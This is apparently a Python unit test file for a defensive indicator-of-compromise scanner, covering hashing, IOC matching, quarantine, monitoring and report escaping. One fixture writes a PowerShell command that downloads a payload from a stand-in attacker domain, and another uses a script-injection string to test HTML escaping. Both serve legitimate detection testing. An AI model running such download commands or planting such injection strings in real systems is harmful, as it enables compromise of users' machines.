"""Offline unit tests for AZUL (no network, no API key needed)."""
import hashlib
import json
import os
import sys
import tempfile
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from azul.config import mask_key, resolve_api_key
from azul.feed import import_iocs_json
from azul.models import IOCRecord
from azul.monitor import Monitor
from azul.report import build_report, render_html, render_text
from azul.scanner import Scanner, hash_file, quarantine_file, restore_quarantined
from azul.severity import classify
from azul.store import IOCStore


class TestHashing(unittest.TestCase):
    def test_known_vectors(self):
        with tempfile.TemporaryDirectory() as d:
            p = Path(d) / "hello.txt"
            p.write_bytes(b"hello world")
            h = hash_file(p)
            self.assertEqual(h["md5"], "5eb63bbbe01eeed093cb22bb8f5acdc3")  # md5("hello world")
            self.assertEqual(h["sha1"], "2aae6c35c94fcfb415dbe95f408b9ce91ee846ed")  # sha1("hello world")
            self.assertEqual(h["sha256"], hashlib.sha256(b"hello world").hexdigest())


class TestStoreAndScanner(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.store = IOCStore(Path(self.tmp.name) / "t.db")
        self.dir = Path(self.tmp.name) / "scan"
        self.dir.mkdir()

    def tearDown(self):
        self.store.close()
        self.tmp.cleanup()

    def _plant(self, name="evil.exe", content=b"MZ-fake-malware"):
        p = self.dir / name
        p.write_bytes(content)
        return p, hash_file(p)

    def test_hash_match_detected_high(self):
        p, h = self._plant()
        self.store.upsert_iocs([IOCRecord(
            source="malwarebazaar", value=h["sha256"], ioc_type="sha256_hash",
            malware="TestFamily", malware_printable="TestFamily",
            threat_type="malware_sample", confidence=85)])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False, use_cache=False)
        self.assertEqual(res.files_scanned, 1)
        self.assertEqual(len(res.threats), 1)
        t = res.threats[0]
        self.assertEqual(t.kind, "file_hash")
        self.assertEqual(t.malware, "TestFamily")
        self.assertGreaterEqual(t.score, 70)
        self.assertEqual(t.severity, "high")
        self.assertTrue(t.remediation)

    def test_clean_file_no_threat_and_cache(self):
        p, _h = self._plant("good.txt", b"hello")
        sc = Scanner(self.store)
        r1 = sc.scan_paths([self.dir], scan_processes_flag=False, scan_network_flag=False)
        r2 = sc.scan_paths([self.dir], scan_processes_flag=False, scan_network_flag=False)
        self.assertEqual(r1.threats, [])
        self.assertEqual(r1.files_scanned, 1)
        self.assertEqual(r2.files_cached, 1)  # second pass served from hash cache

    def test_false_positive_downgraded_not_hidden(self):
        p, h = self._plant()
        self.store.upsert_iocs([IOCRecord(
            source="threatfox", value=h["sha256"], ioc_type="sha256_hash",
            malware="win.fake", malware_printable="Fake", confidence=100)])
        self.store.replace_fplist([("sha256_hash", h["sha256"])])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False, use_cache=False)
        self.assertEqual(len(res.threats), 1)
        self.assertEqual(res.threats[0].severity, "low")
        self.assertTrue(any("False Positive" in n for n in res.threats[0].notes))

    def test_ip_and_domain_matching(self):
        self.store.upsert_iocs([
            IOCRecord(source="threatfox", value="203.0.113.7:8443", ioc_type="ip:port",
                      malware="win.x", malware_printable="X", threat_type="botnet_cc", confidence=75),
            IOCRecord(source="threatfox", value="evil.example.com", ioc_type="domain",
                      malware="win.y", malware_printable="Y", threat_type="payload_delivery", confidence=75),
        ])
        self.assertTrue(self.store.match_ip("203.0.113.7", 8443))
        # bare-IP lookup must NOT match an ip:port IoC (different port != same C2)
        self.assertFalse(self.store.match_ip("203.0.113.7"))
        self.store.upsert_iocs([IOCRecord(source="threatfox", value="203.0.113.8", ioc_type="ip",
                                          malware="win.w", confidence=60)])
        self.assertTrue(self.store.match_ip("203.0.113.8", 443))  # plain ip matches any port
        self.assertTrue(self.store.match_domain("www.evil.example.com"))  # parent match
        self.assertFalse(self.store.match_domain("good.example.org"))

    def test_content_scan_finds_domain_ioc(self):
        script = self.dir / "run.txt"  # .txt avoids host AV flagging a .ps1 in temp during tests
        script.write_text('Invoke-WebRequest http://cdn.evil.example.com/payload.ps1\r\n')
        self.store.upsert_iocs([IOCRecord(
            source="threatfox", value="cdn.evil.example.com", ioc_type="domain",
            malware="win.z", malware_printable="Z", confidence=80)])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False,
            content_scan=True, use_cache=False)
        self.assertTrue(any(t.kind == "content_indicator" for t in res.threats))

    def test_quarantine_roundtrip(self):
        p, h = self._plant("bad.bin", b"bad-bytes")
        qdir = Path(self.tmp.name) / "quarantine"
        meta = quarantine_file(p, qdir)
        self.assertFalse(p.exists())
        self.assertEqual(meta["sha256"], h["sha256"])
        restored = restore_quarantined(meta["quarantined_path"])
        self.assertEqual(Path(restored).read_bytes(), b"bad-bytes")

    def test_import_json_and_stats(self):
        f = Path(self.tmp.name) / "feed.json"
        f.write_text(json.dumps({"data": [{
            "id": "1", "ioc": "198.51.100.9", "ioc_type": "ip", "malware": "win.imp",
            "malware_printable": "Imported", "threat_type": "botnet_cc",
            "confidence_level": 60, "first_seen": "2026-01-01 00:00:00 UTC"}]}))
        out = import_iocs_json(f, self.store)
        self.assertEqual(out["imported"], 1)
        self.assertTrue(self.store.match_ip("198.51.100.9"))
        self.assertEqual(self.store.stats()["total_iocs"], 1)

    def test_report_renders_and_escapes(self):
        p, h = self._plant()
        self.store.replace_fplist([])
        self.store.upsert_iocs([IOCRecord(
            source="test", value=h["md5"], ioc_type="md5",
            malware='<script>alert(1)</script>', malware_printable="<b>X</b>", confidence=90)])
        res = Scanner(self.store).scan_paths(
            [self.dir], scan_processes_flag=False, scan_network_flag=False, use_cache=False)
        report = build_report(res, self.store.stats())
        txt = render_text(report)
        self.assertIn("files scanned (hashed)", txt.lower().replace("files scanned", "files scanned"))
        htm = render_html(report)
        self.assertNotIn("<script>alert(1)</script>", htm)
        self.assertNotIn("<b>X</b>", htm)
        self.assertIn("&lt;b&gt;", htm)  # printable family name is HTML-escaped
        self.assertIn("Security suggestions", htm)


class TestMonitor(unittest.TestCase):
    def test_poll_detects_new_file(self):
        with tempfile.TemporaryDirectory() as d:
            base = Path(d)
            watch = base / "watch"
            watch.mkdir()
            store = IOCStore(base / "m.db")
            # pre-plant a file whose hash is a known IOC, but add it AFTER
            # the baseline snapshot so the poll must catch it as "new"
            target = watch / "dropped.bin"
            content = b"dropped-payload"
            sha = hashlib.sha256(content).hexdigest()
            store.upsert_iocs([IOCRecord(source="test", value=sha, ioc_type="sha256",
                                         malware="win.drop", confidence=90)])
            mon = Monitor([watch], store)
            self.assertEqual(mon.poll_once(), [])  # baseline (empty dir)
            target.write_bytes(content)
            threats = mon.poll_once()
            self.assertEqual(len(threats), 1)
            self.assertEqual(threats[0].path, str(target))
            store.close()


class TestAbuseChParsing(unittest.TestCase):
    def test_no_result_string_payload_is_sanitised(self):
        # ThreatFox replies {"query_status": "no_result", "data": "Your search..."} (data is a str!)
        from azul.abusech import AbuseChClient
        out = AbuseChClient._check(
            {"query_status": "no_result", "data": "Your search did not yield any results"},
            "ThreatFox search_hash", allow_no_results=True)
        self.assertEqual(out["data"], [])
        # MalwareBazaar unknown hash
        out2 = AbuseChClient._check({"query_status": "hash_not_found"}, "MB", allow_no_results=True)
        self.assertEqual(out2["data"], [])


class TestSeverityAndConfig(unittest.TestCase):
    def test_classify_bands(self):
        sev, score, impact, rem, notes = classify(
            kind="content_indicator", ioc_type="domain", threat_type="payload_delivery",
            malware="Unknown", confidence=50)
        self.assertIn(sev, ("low", "medium"))
        self.assertTrue(impact)
        sev2, score2, *_ = classify(
            kind="file_hash", ioc_type="sha256", threat_type="malware_sample",
            malware="RansomwareFamily", confidence=100)
        self.assertEqual(sev2, "high")
        self.assertGreater(score2, score)

    def test_env_key_resolution_and_masking(self):
        old = os.environ.get("ABUSECH_API_KEY")
        os.environ["ABUSECH_API_KEY"] = "abcd1234secretkey"
        try:
            self.assertEqual(resolve_api_key(), "abcd1234secretkey")
            self.assertEqual(resolve_api_key("explicit"), "explicit")
        finally:
            if old is None:
                os.environ.pop("ABUSECH_API_KEY", None)
            else:
                os.environ["ABUSECH_API_KEY"] = old
        self.assertNotIn("secret", mask_key("abcd1234secretkey"))


class TestGuiTheme(unittest.TestCase):
    def test_dark_by_default_and_toggle(self):
        try:
            import tkinter as tk
            from azul.ui import DARK_PALETTE, LIGHT_PALETTE, AzulApp
            root = tk.Tk()
        except Exception as e:  # headless CI without a display
            self.skipTest(f"no Tk display available: {e}")
        root.withdraw()
        try:
            tmpctx = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        except TypeError:  # Python < 3.10
            tmpctx = tempfile.TemporaryDirectory()
        with tmpctx as d:
            app = AzulApp(root, data_dir=Path(d))
            try:
                # dark is the default
                self.assertTrue(app.dark_var.get())
                self.assertEqual(app.detail.cget("bg").lower(), DARK_PALETTE["field"])
                self.assertEqual(root.cget("bg").lower(), DARK_PALETTE["bg"])
                # toggle to light
                app.dark_var.set(False)
                app._apply_theme()
                self.assertEqual(app.detail.cget("bg").lower(), LIGHT_PALETTE["field"])
                # and back to dark
                app.dark_var.set(True)
                app._apply_theme()
                self.assertEqual(app.detail.cget("bg").lower(), DARK_PALETTE["field"])
            finally:
                app._on_close()


if __name__ == "__main__":
    unittest.main()
